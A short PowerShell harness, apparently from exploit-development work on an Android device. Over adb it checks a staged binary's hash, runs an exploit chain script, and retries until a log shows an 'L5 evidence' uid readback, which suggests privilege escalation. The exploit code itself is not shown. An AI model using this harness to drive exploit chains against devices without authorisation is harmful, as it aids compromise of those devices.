# Round 106: repeat the park-after-store chain until a sample survives and the
# /proc uid readback lands.  That line is the L5 evidence.
param([int]$Attempts = 8)
$ErrorActionPreference = 'Continue'
$adb = 'adb'
$md5 = '71fb516d2e9d689be283d54757237cd0'

function Wait-Boot {
    for ($i = 0; $i -lt 60; $i++) {
        $d = (& $adb devices 2>$null) -join ' '
        if ($d -match "`tdevice") {
            $b = (& $adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { Start-Sleep -Seconds 4; return $true }
        }
        Start-Sleep -Seconds 5
    }
    return $false
}

for ($n = 1; $n -le $Attempts; $n++) {
    if (-not (Wait-Boot)) { Write-Output "attempt ${n}: device never booted"; break }
    $got = (& $adb shell "md5sum /data/local/tmp/glkMW" 2>$null) -join ''
    if ($got -notmatch $md5) { Write-Output "attempt ${n}: md5 mismatch"; break }
    $null = & $adb shell "sh /data/local/tmp/l5_r90like.sh" 2>&1
    Start-Sleep -Seconds 2
    $log = (& $adb shell "cat /data/local/tmp/l5_r122.log 2>/dev/null" 2>$null) -join "`n"
    $ev = [regex]::Matches($log, 'L5 evidence: [^\r\n]*') | Select-Object -Last 1
    $park = $log -match 'parking before any further syscall'
    if ($ev) {
        Write-Output ("attempt ${n}: *** " + $ev.Value + " ***")
        break
    }
    if ($park) {
        Write-Output ("attempt ${n}: survived but no uid line")
        continue
    }
    Write-Output "attempt ${n}: chain died"
}
